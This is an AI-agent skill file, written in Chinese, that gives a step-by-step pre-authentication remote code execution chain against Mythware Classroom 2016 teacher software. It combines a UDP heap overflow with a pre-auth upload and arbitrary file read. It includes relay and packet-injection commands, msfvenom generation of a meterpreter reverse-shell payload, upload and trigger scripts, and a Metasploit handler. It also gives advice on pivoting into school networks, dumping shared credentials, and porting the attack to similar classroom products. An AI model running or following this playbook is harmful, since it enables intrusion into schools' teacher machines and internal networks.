---
name: mythware-classroom-rce
aliases: ["极域教师端能打吗", "教室管理软件预认证打命令", "学生机管理端有洞吗", "极域那套怎么进"]
description: "Use when 打极域课堂/Mythware 教师端：预认证 RCE。"
---

# 极域课堂 Mythware Teacher 2016 — UDP 堆溢出 + 上传 → 预认证 RCE

教育网存量大，教师机常是内网跳板。2026-10 实测链（`yanghua11/MythwareTeacherVuln-2016`，2.7.0.13488），两个预认证问题拼接：

| 面 | 端口 | 问题 |
|---|---|---|
| 块接收事务 | **UDP 4705** | 堆溢出，改 handler vtable 为固定 IAT 地址，落到 `WinExec`，**命令最多 4 字符** |
| 媒体服务 | **TCP 4806** | 预认证上传 + 任意读文件 |

组合：**上传短文件名 EXE（1–4 字符主干）→ 用 4 字符命令触发它**。

## 0. 前置判据

- 4705 只在**教师端登录后**才绑；扫到端口关 ≠ 没装。
- 教师端常绑在虚拟网卡（如 `172.27.144.1`，VMware/VirtualBox 主机网段），**从真实网段直接 `sendto` 到它会返回成功但教师端不建事务**。
- 版本：2016（2.7.0.13488）适用；**2021 版端口和虚表都不一样，不适用**。

## 1. 关键坑：块接收在 L2，不是 UDP socket

普通 `sendto` 到 `172.27.144.1` 返回成功但无事务建立。两条路：

```bash
# ① 中继：把真实网段的 UDP 转成教师虚拟网卡上的 L2 帧
python exploit/udp_relay.py \
  --listen-ip 10.16.74.105 --listen-port 4705 \
  --target 172.27.144.1 --target-port 4705 \
  --spoof-src 172.27.144.200 --allow 10.16.64.0/18

# ② Npcap 直注（需管理员 + Npcap）
python exploit/npcap_inject_poc.py
```

同网段直连可跳过。

## 2. 完整打法

```bash
# ① payload：文件名主干 1–4 ASCII 字符（触发包 +4 的版本字段 NUL 卡出的限制）
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<攻击机> LPORT=4444 -f exe -o rce.exe
python tools/make_payload.py --lhost <攻击机> --lport 4444 --name rce

# ② 上传（目标目录须可写且在 WinExec 搜索路径：教师 CWD / 应用目录 / PATH）
python exploit/media_upload.py rce.exe "F:\Program\Mythware"

# ③ 触发（堆布局靠运气，150 包起）
python exploit/remote_batch_rce.py \
  --target 172.27.144.1 --send-ip <攻击机> \
  --port 4705 --count 150 --command4 rce --no-verify

# ④ 收 session
use exploit/multi/handler   # windows/meterpreter/reverse_tcp
```

## 3. 成功率与重启纪律

- 命中看堆布局：`H-B=0x58` 的事务不是每次都有。**150 包起步，不行 200/300**。
- **成功一次后基本要重启教师端**才能再打。
- 上传完成/关闭的响应路径会崩，RST 只是把崩溃延后。17KB 左右间隔 5ms 够，更大从 30ms 起。
- 上传**不截断同名文件**（尾部留旧内容）→ 每次换新名字。
- 上传到 `Program Files` 可能被 UAC 虚拟化到 `VirtualStore`（不在搜索路径）→ 用教师 CWD / 可写 PATH，或教师以管理员跑。

## 4. 上传之外的媒体面

`media_read.py` 对 4806 做预认证任意读 —— 拿教师机配置文件、课件、内网共享路径清单，不必先 RCE。先读后打，能定位可写目录和教师 CWD。

## 5. 横向价值

教师机通常是**多网卡**（校园网 + 教学网段），拿下即进教学区内网。同网段常见：学生机统一镜像、电子教室管理端、录播/考试系统。拿到教师机先 dump 本地配置里的管理端地址和共享凭据。

## 6. 同族产品

- 极域 2021 / 极域 V6：端口与虚表不同，需重做偏移。
- 同类电子教室：联想传奇、红蜘蛛、苏亚星 —— 都是「教师端 UDP 广播 + 客户端高权限」，一套堆溢出思路可平移，偏移各自重测。
